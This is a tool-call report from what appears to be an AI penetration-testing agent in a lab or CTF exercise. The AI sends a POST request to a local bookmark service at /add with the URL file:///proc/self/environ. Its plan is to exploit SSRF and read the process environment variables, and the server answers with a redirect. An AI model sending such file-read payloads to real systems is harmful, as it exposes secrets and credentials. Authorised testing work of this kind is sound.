# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: add_ssrf_environ_bookmark
- **Call ID**: 3KtOF6mAWzRN0sGV97UD9E8sVqj

## Parameters

Parameter generation took **2.33s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","identifier":"add_ssrf_environ_bookmark","call_expectations":"~3s, POST提交file:///proc/self/environ书签返回302即成功；随后需GET /list观察是否SSRF回显环境变量","params":{"headers":"Cookie: user=c5d5831d22424551a7a0ccd378939311\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36","https":"auto","method":"POST","post-params":"name=pwn&url=file:///proc/self/environ","redirect-times":0,"regexp-match":"(?i)set-cookie|error|exception","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32864/add"}}
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: user=c5d5831d22424551a7a0ccd378939311
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
https: auto
method: POST
post-params: name=pwn&url=file:///proc/self/environ
redirect-times: 0
regexp-match: (?i)set-cookie|error|exception
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32864/add
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32864/add)
[info] request packet (340 bytes):
POST /add HTTP/1.1
Host: 127.0.0.1:32864
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: user=c5d5831d22424551a7a0ccd378939311
Content-Type: application/x-www-form-urlencoded
Content-Length: 50

name=pwn&url=file%3A%2F%2F%2Fproc%2Fself%2Fenviron
[info] remote 127.0.0.1:32864 is open
[info] dns: 355ns, connect: 230.192µs, server: 3.434713ms, total: 4.121769ms
[info] response: HTTP/1.1 302 FOUND (body size: 197)
[info] request packet [size:340] saved to /home/djx/yakit-projects/temp/http-request-3619498111.txt
[info] response packet [size:430] saved to /home/djx/yakit-projects/temp/http-response-1767745919.txt
[info] response packet (430 bytes):
HTTP/1.1 302 FOUND
Date: Sat, 12 Dec 2026 01:28:19 GMT
Server: Apache/2.4.67 (Debian)
Location: /list
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 197

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/list">/list</a>. If not, click the link.

[info] searching regexp pattern: (?i)set-cookie|error|exception
``````````

## STDERR

(empty)
